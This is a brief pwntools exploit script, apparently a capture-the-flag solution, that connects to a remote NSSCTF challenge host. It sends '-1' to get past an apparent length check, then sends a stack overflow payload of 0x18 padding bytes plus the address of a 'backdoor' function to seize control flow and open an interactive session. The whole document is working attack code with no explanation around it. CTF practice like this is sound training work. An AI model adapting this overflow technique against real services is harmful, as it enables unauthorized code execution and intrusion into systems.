from pwn import *

context(log_level = 'debug')

q = remote("node4.anna.nssctf.cn", "26482")

# backdoor	.text	0000000000400726	00000015	00000008		R	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * (0x10 + 0x8), p64(0x400726))
q.sendline(b'-1')
q.sendline(payload)
q.interactive()

